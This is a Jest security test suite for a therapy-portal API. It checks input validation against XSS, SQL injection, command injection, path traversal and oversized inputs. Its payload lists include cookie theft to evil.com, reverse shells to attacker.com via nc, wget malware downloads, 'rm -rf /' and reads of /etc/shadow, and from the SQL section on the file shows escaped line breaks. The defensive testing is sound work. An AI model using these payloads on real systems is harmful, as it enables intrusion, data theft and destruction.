/**
 * INPUT VALIDATION SECURITY TEST SUITE
 * 
 * This test suite validates input sanitization and validation mechanisms
 * to prevent injection attacks, XSS, and other input-based vulnerabilities.
 * 
 * Key Security Areas:
 * 1. Cross-Site Scripting (XSS) Prevention
 * 2. SQL Injection Prevention
 * 3. Command Injection Prevention  
 * 4. Path Traversal Prevention
 * 5. XML/XXE Injection Prevention
 * 6. LDAP Injection Prevention
 * 7. HTML/JavaScript Sanitization
 * 8. Input Length and Format Validation
 */

import { describe, it, expect, beforeEach, afterEach } from '@jest/globals';
import { createClient, SupabaseClient } from '@supabase/supabase-js';
import fetch from 'node-fetch';
import DOMPurify from 'dompurify';
import { JSDOM } from 'jsdom';

describe('🛡️ Input Validation Security Suite', () => {
  let supabase: SupabaseClient;
  let testUser: any = null;
  let authToken: string = '';
  let apiBaseUrl: string;
  let validationViolations: any[] = [];

  beforeEach(async () => {
    supabase = createClient(
      process.env.VITE_SUPABASE_URL || 'http://localhost:54321',
      process.env.SUPABASE_SERVICE_ROLE_KEY || 'test-service-key'
    );

    apiBaseUrl = `${process.env.VITE_SUPABASE_URL}/functions/v1`;

    // Create test user
    const testEmail = `input-validation-${Date.now()}@example.com`;
    const { data: user } = await supabase.auth.signUp({
      email: testEmail,
      password: 'SecureTestPassword123!'
    });

    if (user.user) {
      testUser = user.user;
      
      // Get auth token
      const { data: signInData } = await supabase.auth.signInWithPassword({
        email: testEmail,
        password: 'SecureTestPassword123!'
      });
      
      authToken = signInData.session?.access_token || '';
    }
  });

  afterEach(async () => {
    // Cleanup test user
    if (testUser?.id) {
      try {
        await supabase.auth.admin.deleteUser(testUser.id);
      } catch (error) {
        console.warn(`Failed to cleanup test user: ${testUser.id}`);
      }
    }
  });

  describe('🚨 Cross-Site Scripting (XSS) Prevention', () => {
    it('should prevent stored XSS attacks', async () => {
      const xssPayloads = [
        '<script>alert("XSS")</script>',
        '<img src="x" onerror="alert(\\'XSS\\')">',
        '<svg onload="alert(\\'XSS\\')">',
        '<iframe src="javascript:alert(\\'XSS\\')">',
        '<body onload="alert(\\'XSS\\')">',
        '<div onclick="alert(\\'XSS\\')">Click me</div>',
        '<input type="text" onfocus="alert(\\'XSS\\')">',
        '<link rel="stylesheet" href="javascript:alert(\\'XSS\\')">',
        '<style>body{background:url(\\"javascript:alert(\\'XSS\\')\\")}</style>',
        '<meta http-equiv="refresh" content="0;url=javascript:alert(\\'XSS\\')">',
        '"><script>alert("XSS")</script>',
        '\\"><script>alert("XSS")</script>',
        '</script><script>alert("XSS")</script>',
        '<script>document.location="http://evil.com/steal?cookie="+document.cookie</script>',
        '<object data="javascript:alert(\\'XSS\\')">',
        '<embed src="javascript:alert(\\'XSS\\')">',
        '<applet code="javascript:alert(\\'XSS\\')">',
        '<form action="javascript:alert(\\'XSS\\')">',
        '<isindex type=image src=1 onerror=alert(\\'XSS\\')>',
        '<img src=1 href=1 onerror="javascript:alert(\\'XSS\\')">',
        '<audio src=1 href=1 onerror="javascript:alert(\\'XSS\\')">',
        '<video src=1 href=1 onerror="javascript:alert(\\'XSS\\')">',
        '<source src=1 href=1 onerror="javascript:alert(\\'XSS\\')">',
        '<input autofocus onfocus=alert(\\'XSS\\')>',
        '<select onfocus=alert(\\'XSS\\') autofocus>',
        '<textarea autofocus onfocus=alert(\\'XSS\\')>',
        '<keygen autofocus onfocus=alert(\\'XSS\\')>',
        '<marquee onstart=alert(\\'XSS\\')>',
        '<details open ontoggle=alert(\\'XSS\\')>'
      ];

      const xssVulnerabilities: any[] = [];

      for (const payload of xssPayloads) {
        // Test profile update with XSS payload
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${authToken}`
          },
          body: JSON.stringify({
            operation: 'update_user_profile',
            data: {
              first_name: payload,
              bio: payload,
              notes: payload
            }
          })
        });

        if (response.ok) {
          const result = await response.json();
          const responseText = JSON.stringify(result);
          
          // Check if payload was stored without sanitization
          if (responseText.includes('<script>') ||
              responseText.includes('javascript:') ||
              responseText.includes('onerror=') ||
              responseText.includes('onload=') ||
              responseText.includes('onfocus=') ||
              responseText.includes('onclick=')) {
            xssVulnerabilities.push({
              severity: 'high',
              type: 'Stored XSS',
              payload: payload.substring(0, 50) + '...',
              field: 'profile_fields'
            });
          }
        }

        // Test message/comment functionality
        const messageResponse = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${authToken}`
          },
          body: JSON.stringify({
            operation: 'send_message',
            data: {
              content: payload,
              recipient_id: 'test-recipient'
            }
          })
        });

        if (messageResponse.ok) {
          const messageResult = await messageResponse.json();
          const messageText = JSON.stringify(messageResult);
          
          if (messageText.includes('<script>') ||
              messageText.includes('javascript:')) {
            xssVulnerabilities.push({
              severity: 'high',
              type: 'Stored XSS in Messages',
              payload: payload.substring(0, 50) + '...',
              field: 'message_content'
            });
          }
        }
      }

      expect(xssVulnerabilities.length).toBe(0);
      validationViolations.push(...xssVulnerabilities);
    });

    it('should prevent reflected XSS attacks', async () => {
      const reflectedXssPayloads = [
        '<script>alert("Reflected XSS")</script>',
        '"><script>alert("Reflected XSS")</script>',
        '\\"><script>alert("Reflected XSS")</script>',
        '<img src=x onerror=alert("Reflected XSS")>',
        'javascript:alert("Reflected XSS")',
        '"><img src=x onerror=alert("Reflected XSS")>',
        '</title><script>alert("Reflected XSS")</script>',
        '"><svg onload=alert("Reflected XSS")>',
        '\\'><script>alert("Reflected XSS")</script>',
        '<iframe src="javascript:alert(\\'Reflected XSS\\')">',
        '<body onload=alert("Reflected XSS")>',
        '<input onfocus=alert("Reflected XSS") autofocus>',
        '<select onfocus=alert("Reflected XSS") autofocus>',
        '<textarea onfocus=alert("Reflected XSS") autofocus>',
        '<details open ontoggle=alert("Reflected XSS")>'
      ];

      const reflectedVulnerabilities: any[] = [];

      for (const payload of reflectedXssPayloads) {
        // Test search functionality
        const searchResponse = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${authToken}`
          },
          body: JSON.stringify({
            operation: 'search_users',
            data: { query: payload }
          })
        });

        if (searchResponse.ok) {
          const searchResult = await searchResponse.json();
          const searchText = JSON.stringify(searchResult);
          
          // Check if payload is reflected without encoding
          if (searchText.includes(payload)) {
            reflectedVulnerabilities.push({
              severity: 'high',
              type: 'Reflected XSS in Search',
              payload: payload.substring(0, 50) + '...'
            });
          }
        }

        // Test error messages with user input
        const errorResponse = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${authToken}`
          },
          body: JSON.stringify({
            operation: 'get_user_profile',
            data: { user_id: payload }
          })
        });

        if (errorResponse.status >= 400) {
          const errorText = await errorResponse.text();
          
          if (errorText.includes(payload) && 
              (errorText.includes('<script>') || errorText.includes('javascript:'))) {
            reflectedVulnerabilities.push({
              severity: 'medium',
              type: 'Reflected XSS in Error Messages',
              payload: payload.substring(0, 50) + '...'
            });
          }
        }
      }

      expect(reflectedVulnerabilities.length).toBe(0);
      validationViolations.push(...reflectedVulnerabilities);
    });

    it('should prevent DOM-based XSS attacks', async () => {
      // Test client-side XSS sanitization
      const window = new JSDOM('').window;
      const purify = DOMPurify(window as any);

      const domXssPayloads = [
        '<script>alert("DOM XSS")</script>',
        '<img src=x onerror=alert("DOM XSS")>',
        '<svg onload=alert("DOM XSS")>',
        '<iframe srcdoc="<script>alert(\\'DOM XSS\\')</script>">',
        '<object data="javascript:alert(\\'DOM XSS\\')">',
        '<embed src="javascript:alert(\\'DOM XSS\\')">',
        '<link rel=import href="javascript:alert(\\'DOM XSS\\')">',
        '<meta http-equiv=refresh content="0;javascript:alert(\\'DOM XSS\\')">',
        '<form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id=">',
        '<maction><animate><set attributename="href" to="javascript:alert(\\'DOM XSS\\')">',
        '<math><mi//xlink:href="data:x,<script>alert(\\'DOM XSS\\')</script>">',
        '<table><td><select><datalist><option value="</datalist></select></td></table>',
        '<iframe src="data:text/html,<script>alert(\\'DOM XSS\\')</script>">',
        '<object data="data:text/html,<script>alert(\\'DOM XSS\\')</script>">',
        '<isindex type=submit style=width:100%;height:100% value=click src="#" formaction="javascript:alert(\\'DOM XSS\\')">',
        '<video poster=javascript:alert(\\'DOM XSS\\')>',
        '<video controls><source src="validvideo.mp4" type="video/mp4"><track src="javascript:alert(\\'DOM XSS\\')" kind=subtitles></video>',
        '<audio autoplay controls><source src="javascript:alert(\\'DOM XSS\\')"></audio>',
        '<input type=image src="validimage.png" formaction="javascript:alert(\\'DOM XSS\\')">',
        '<button formaction="javascript:alert(\\'DOM XSS\\')">Click</button>'
      ];

      const domVulnerabilities: any[] = [];

      for (const payload of domXssPayloads) {
        // Test sanitization
        const sanitized = purify.sanitize(payload);
        
        // Check if dangerous elements remain after sanitization
        if (sanitized.includes('<script>') ||
            sanitized.includes('javascript:') ||
            sanitized.includes('onerror=') ||
            sanitized.includes('onload=')) {
          domVulnerabilities.push({
            severity: 'high',
            type: 'DOM XSS Sanitization Bypass',
            payload: payload.substring(0, 50) + '...',
            sanitized: sanitized.substring(0, 50) + '...'
          });
        }
      }

      expect(domVulnerabilities.length).toBe(0);
      validationViolations.push(...domVulnerabilities);
    });
  });

  describe('💉 SQL Injection Prevention', () => {
    it('should prevent classic SQL injection', async () => {
      const sqlInjectionPayloads = [
        \"'; DROP TABLE user_profiles; --\",
        \"' OR '1'='1' --\",
        \"'; INSERT INTO user_profiles (email) VALUES ('hacker@evil.com'); --\",
        \"' UNION SELECT username, password FROM auth.users --\",
        \"admin'--\",
        \"admin' /*\",
        \"' OR 1=1#\",\n        \"' OR 'x'='x\",\n        \"1'; EXEC xp_cmdshell('dir'); --\",\n        \"'; WAITFOR DELAY '00:00:10'; --\",\n        \"' AND (SELECT SUBSTRING(@@version,1,1))='M'; --\",\n        \"' UNION SELECT null,username,password,null FROM users; --\",\n        \"'; UPDATE users SET password='hacked' WHERE username='admin'; --\",\n        \"' OR (SELECT COUNT(*) FROM information_schema.tables)>0 --\",\n        \"'; CREATE USER hacker IDENTIFIED BY 'password'; --\",\n        \"' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a); --\",\n        \"' OR SLEEP(10) --\",\n        \"'; SELECT pg_sleep(10); --\",\n        \"' UNION SELECT schema_name FROM information_schema.schemata; --\",\n        \"'; COPY (SELECT '') TO PROGRAM 'nc attacker.com 4444 -e /bin/bash'; --\"\n      ];\n\n      const sqlInjectionVulnerabilities: any[] = [];\n\n      for (const payload of sqlInjectionPayloads) {\n        const startTime = Date.now();\n        \n        // Test user search with injection payload\n        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'search_users',\n            data: { query: payload }\n          })\n        });\n\n        const responseTime = Date.now() - startTime;\n\n        // Check for time-based injection (delay indicates successful injection)\n        if (responseTime > 8000) {\n          sqlInjectionVulnerabilities.push({\n            severity: 'critical',\n            type: 'Time-based SQL Injection',\n            payload: payload.substring(0, 50) + '...',\n            responseTime: responseTime\n          });\n        }\n\n        // Check for error-based injection\n        if (response.status === 500) {\n          const errorText = await response.text();\n          if (errorText.toLowerCase().includes('sql') ||\n              errorText.toLowerCase().includes('syntax') ||\n              errorText.toLowerCase().includes('postgres') ||\n              errorText.toLowerCase().includes('mysql') ||\n              errorText.toLowerCase().includes('column') ||\n              errorText.toLowerCase().includes('relation')) {\n            sqlInjectionVulnerabilities.push({\n              severity: 'critical',\n              type: 'Error-based SQL Injection',\n              payload: payload.substring(0, 50) + '...',\n              error: errorText.substring(0, 100) + '...'\n            });\n          }\n        }\n\n        // Check for union-based injection success\n        if (response.ok) {\n          const result = await response.json();\n          if (result.data && Array.isArray(result.data) && result.data.length > 1000) {\n            // Unexpectedly large result set might indicate union injection\n            sqlInjectionVulnerabilities.push({\n              severity: 'critical',\n              type: 'Union-based SQL Injection',\n              payload: payload.substring(0, 50) + '...',\n              resultCount: result.data.length\n            });\n          }\n        }\n      }\n\n      expect(sqlInjectionVulnerabilities.length).toBe(0);\n      validationViolations.push(...sqlInjectionVulnerabilities);\n    });\n\n    it('should prevent blind SQL injection', async () => {\n      const blindSqlPayloads = [\n        \"test' AND (SELECT COUNT(*) FROM user_profiles)>0 --\",\n        \"test' AND (SELECT LENGTH(email) FROM user_profiles LIMIT 1)>5 --\",\n        \"test' AND (SELECT SUBSTRING(email,1,1) FROM user_profiles LIMIT 1)='a' --\",\n        \"test' AND (SELECT ASCII(SUBSTRING(email,1,1)) FROM user_profiles LIMIT 1)>64 --\",\n        \"test' AND EXISTS(SELECT 1 FROM user_profiles WHERE email LIKE 'admin%') --\",\n        \"test' AND (SELECT user())='root@localhost' --\",\n        \"test' AND (SELECT database())='heartconnect' --\",\n        \"test' AND (SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1)='user_profiles' --\",\n        \"test' AND (SELECT COUNT(column_name) FROM information_schema.columns WHERE table_name='user_profiles')>5 --\",\n        \"test' AND (SELECT version()) LIKE '%PostgreSQL%' --\"\n      ];\n\n      const blindInjectionVulnerabilities: any[] = [];\n\n      for (const payload of blindSqlPayloads) {\n        const trueResponse = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'search_users',\n            data: { query: payload }\n          })\n        });\n\n        // Test with modified condition that should return false\n        const falsePayload = payload.replace('>0', '<0').replace('>5', '<0').replace('>64', '<0');\n        const falseResponse = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'search_users',\n            data: { query: falsePayload }\n          })\n        });\n\n        // If responses differ, might indicate blind SQL injection\n        if (trueResponse.ok && falseResponse.ok) {\n          const trueResult = await trueResponse.json();\n          const falseResult = await falseResponse.json();\n          \n          if (JSON.stringify(trueResult) !== JSON.stringify(falseResult)) {\n            blindInjectionVulnerabilities.push({\n              severity: 'high',\n              type: 'Boolean-based Blind SQL Injection',\n              payload: payload.substring(0, 50) + '...'\n            });\n          }\n        }\n      }\n\n      expect(blindInjectionVulnerabilities.length).toBe(0);\n      validationViolations.push(...blindInjectionVulnerabilities);\n    });\n  });\n\n  describe('⚡ Command Injection Prevention', () => {\n    it('should prevent OS command injection', async () => {\n      const commandInjectionPayloads = [\n        'test; cat /etc/passwd',\n        'test && ls -la',\n        'test | whoami',\n        'test; curl http://evil.com/exfiltrate',\n        '$(cat /etc/passwd)',\n        '`whoami`',\n        'test; rm -rf /',\n        'test && wget http://malware.com/payload -O /tmp/malware',\n        'test; nc -e /bin/bash attacker.com 4444',\n        'test && echo vulnerable > /tmp/pwned',\n        'test; python -c \"import os; os.system(\\'id\\')\"',\n        'test && node -e \"require(\\'child_process\\').exec(\\'id\\')\"',\n        'test; php -r \"system(\\'id\\');\"',\n        'test && ruby -e \"system(\\'id\\')\"',\n        'test; perl -e \"system(\\'id\\')\"',\n        'test && powershell.exe Get-Process',\n        'test; cmd.exe /c dir',\n        'test && bash -c \"id\"',\n        'test; sh -c \"whoami\"',\n        'test && zsh -c \"pwd\"'\n      ];\n\n      const commandInjectionVulnerabilities: any[] = [];\n\n      for (const payload of commandInjectionPayloads) {\n        // Test file processing functionality\n        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'process_file',\n            data: { filename: payload }\n          })\n        });\n\n        // Command injection would likely cause server errors or unexpected output\n        if (response.status === 500) {\n          const errorText = await response.text();\n          if (errorText.includes('command') ||\n              errorText.includes('exec') ||\n              errorText.includes('system') ||\n              errorText.includes('sh: ') ||\n              errorText.includes('bash: ') ||\n              errorText.includes('/bin/')) {\n            commandInjectionVulnerabilities.push({\n              severity: 'critical',\n              type: 'OS Command Injection',\n              payload: payload.substring(0, 50) + '...'\n            });\n          }\n        }\n\n        // Test backup/export functionality\n        const backupResponse = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'export_data',\n            data: { \n              format: payload,\n              output_path: payload\n            }\n          })\n        });\n\n        if (backupResponse.status === 500) {\n          const backupErrorText = await backupResponse.text();\n          if (backupErrorText.includes('command') ||\n              backupErrorText.includes('exec')) {\n            commandInjectionVulnerabilities.push({\n              severity: 'critical',\n              type: 'Command Injection in Export',\n              payload: payload.substring(0, 50) + '...'\n            });\n          }\n        }\n      }\n\n      expect(commandInjectionVulnerabilities.length).toBe(0);\n      validationViolations.push(...commandInjectionVulnerabilities);\n    });\n  });\n\n  describe('📂 Path Traversal Prevention', () => {\n    it('should prevent directory traversal attacks', async () => {\n      const pathTraversalPayloads = [\n        '../../../etc/passwd',\n        '..\\\\..\\\\..\\\\windows\\\\system32\\\\config\\\\sam',\n        '....//....//....//etc//passwd',\n        '..%2F..%2F..%2Fetc%2Fpasswd',\n        '..%5c..%5c..%5cwindows%5csystem32%5cconfig%5csam',\n        '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',\n        '..%252f..%252f..%252fetc%252fpasswd',\n        '/etc/passwd',\n        '/etc/shadow',\n        '/etc/hosts',\n        '/proc/version',\n        '/proc/self/environ',\n        'C:\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts',\n        'C:\\\\boot.ini',\n        '/var/log/apache2/access.log',\n        '/var/log/nginx/access.log',\n        '../../../../../../../etc/passwd%00.jpg',\n        '....\\\\....\\\\....\\\\....\\\\windows\\\\system32\\\\config\\\\sam',\n        '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',\n        '..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd'\n      ];\n\n      const pathTraversalVulnerabilities: any[] = [];\n\n      for (const payload of pathTraversalPayloads) {\n        // Test file download/read functionality\n        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'download_file',\n            data: { file_path: payload }\n          })\n        });\n\n        if (response.ok) {\n          const result = await response.text();\n          // Check if sensitive file contents are returned\n          if (result.includes('root:') ||\n              result.includes('[boot loader]') ||\n              result.includes('127.0.0.1') ||\n              result.includes('localhost') ||\n              result.includes('kernel') ||\n              result.includes('password')) {\n            pathTraversalVulnerabilities.push({\n              severity: 'critical',\n              type: 'Path Traversal - File Access',\n              payload: payload,\n              evidence: result.substring(0, 100) + '...'\n            });\n          }\n        }\n\n        // Test file upload path validation\n        const uploadResponse = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'upload_file',\n            data: { \n              filename: payload,\n              content: 'test content'\n            }\n          })\n        });\n\n        // Should reject attempts to upload to system directories\n        if (uploadResponse.ok && (payload.includes('/etc/') || payload.includes('/var/') || payload.includes('windows'))) {\n          pathTraversalVulnerabilities.push({\n            severity: 'high',\n            type: 'Path Traversal - File Upload',\n            payload: payload\n          });\n        }\n      }\n\n      expect(pathTraversalVulnerabilities.length).toBe(0);\n      validationViolations.push(...pathTraversalVulnerabilities);\n    });\n  });\n\n  describe('🔤 Input Length and Format Validation', () => {\n    it('should enforce input length limits', async () => {\n      const longInputTests = [\n        { field: 'first_name', maxLength: 50, testValue: 'A'.repeat(1000) },\n        { field: 'last_name', maxLength: 50, testValue: 'B'.repeat(1000) },\n        { field: 'email', maxLength: 255, testValue: 'C'.repeat(500) + '@example.com' },\n        { field: 'bio', maxLength: 2000, testValue: 'D'.repeat(10000) },\n        { field: 'phone', maxLength: 20, testValue: '1'.repeat(100) },\n        { field: 'address', maxLength: 500, testValue: 'E'.repeat(2000) }\n      ];\n\n      const lengthValidationViolations: any[] = [];\n\n      for (const test of longInputTests) {\n        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'update_user_profile',\n            data: {\n              [test.field]: test.testValue\n            }\n          })\n        });\n\n        // Should reject overly long inputs\n        if (response.ok) {\n          const result = await response.json();\n          if (!result.error) {\n            lengthValidationViolations.push({\n              severity: 'medium',\n              type: 'Input Length Validation Missing',\n              field: test.field,\n              inputLength: test.testValue.length,\n              expectedMaxLength: test.maxLength\n            });\n          }\n        }\n      }\n\n      expect(lengthValidationViolations.length).toBe(0);\n      validationViolations.push(...lengthValidationViolations);\n    });\n\n    it('should validate input formats', async () => {\n      const formatValidationTests = [\n        { field: 'email', invalidValues: ['notanemail', 'missing@', '@missing.com', 'spaces @example.com'] },\n        { field: 'phone', invalidValues: ['abc123', '1234567890123456789', '+++123'] },\n        { field: 'date_of_birth', invalidValues: ['not-a-date', '13/32/2023', '2023-13-45'] },\n        { field: 'website', invalidValues: ['not-a-url', 'javascript:alert(1)', 'data:text/html,<script>'] }\n      ];\n\n      const formatViolations: any[] = [];\n\n      for (const test of formatValidationTests) {\n        for (const invalidValue of test.invalidValues) {\n          const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n            method: 'POST',\n            headers: {\n              'Content-Type': 'application/json',\n              'Authorization': `Bearer ${authToken}`\n            },\n            body: JSON.stringify({\n              operation: 'update_user_profile',\n              data: {\n                [test.field]: invalidValue\n              }\n            })\n          });\n\n          // Should reject invalid format\n          if (response.ok) {\n            const result = await response.json();\n            if (!result.error) {\n              formatViolations.push({\n                severity: 'medium',\n                type: 'Format Validation Missing',\n                field: test.field,\n                invalidValue: invalidValue\n              });\n            }\n          }\n        }\n      }\n\n      expect(formatViolations.length).toBe(0);\n      validationViolations.push(...formatViolations);\n    });\n\n    it('should prevent buffer overflow attacks', async () => {\n      const bufferOverflowPayloads = [\n        'A'.repeat(100000),    // 100KB\n        'B'.repeat(1000000),   // 1MB\n        'C'.repeat(10000000),  // 10MB\n        '\\x00'.repeat(10000),  // Null bytes\n        '\\xFF'.repeat(10000),  // High bytes\n        '\\x01'.repeat(10000)   // Low bytes\n      ];\n\n      const bufferOverflowVulnerabilities: any[] = [];\n\n      for (const payload of bufferOverflowPayloads) {\n        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {\n          method: 'POST',\n          headers: {\n            'Content-Type': 'application/json',\n            'Authorization': `Bearer ${authToken}`\n          },\n          body: JSON.stringify({\n            operation: 'update_user_profile',\n            data: {\n              notes: payload\n            }\n          })\n        });\n\n        // Server should handle large payloads gracefully\n        if (response.status === 500) {\n          const errorText = await response.text();\n          if (errorText.includes('memory') ||\n              errorText.includes('buffer') ||\n              errorText.includes('overflow')) {\n            bufferOverflowVulnerabilities.push({\n              severity: 'medium',\n              type: 'Buffer Overflow Vulnerability',\n              payloadSize: payload.length\n            });\n          }\n        }\n      }\n\n      expect(bufferOverflowVulnerabilities.length).toBe(0);\n      validationViolations.push(...bufferOverflowVulnerabilities);\n    });\n  });\n\n  afterAll(() => {\n    // Generate validation report\n    if (validationViolations.length > 0) {\n      console.log('\\n⚠️ INPUT VALIDATION VULNERABILITIES DETECTED:');\n      \n      const criticalViolations = validationViolations.filter(v => v.severity === 'critical');\n      const highViolations = validationViolations.filter(v => v.severity === 'high');\n      const mediumViolations = validationViolations.filter(v => v.severity === 'medium');\n      \n      if (criticalViolations.length > 0) {\n        console.log('\\n🚨 CRITICAL VULNERABILITIES:');\n        criticalViolations.forEach((v, i) => {\n          console.log(`${i + 1}. ${v.type}`);\n          console.log(`   Payload: ${v.payload || 'N/A'}`);\n          console.log(`   Field: ${v.field || 'N/A'}`);\n        });\n      }\n      \n      if (highViolations.length > 0) {\n        console.log('\\n⚠️ HIGH RISK VULNERABILITIES:');\n        highViolations.forEach((v, i) => {\n          console.log(`${i + 1}. ${v.type}`);\n          console.log(`   Details: ${v.payload || v.field || 'See test output'}`);\n        });\n      }\n      \n      if (mediumViolations.length > 0) {\n        console.log('\\n📋 MEDIUM RISK ISSUES:');\n        console.log(`Found ${mediumViolations.length} medium-severity validation issues`);\n      }\n      \n      console.log('\\n💡 RECOMMENDATIONS:');\n      console.log('1. Implement comprehensive input sanitization');\n      console.log('2. Use parameterized queries to prevent SQL injection');\n      console.log('3. Validate and encode all user inputs');\n      console.log('4. Implement proper file path validation');\n      console.log('5. Set strict input length and format limits');\n      console.log('6. Use Content Security Policy (CSP) headers');\n      console.log('7. Implement server-side validation for all inputs');\n    } else {\n      console.log('\\n✅ ALL INPUT VALIDATION SECURITY TESTS PASSED');\n    }\n  });\n});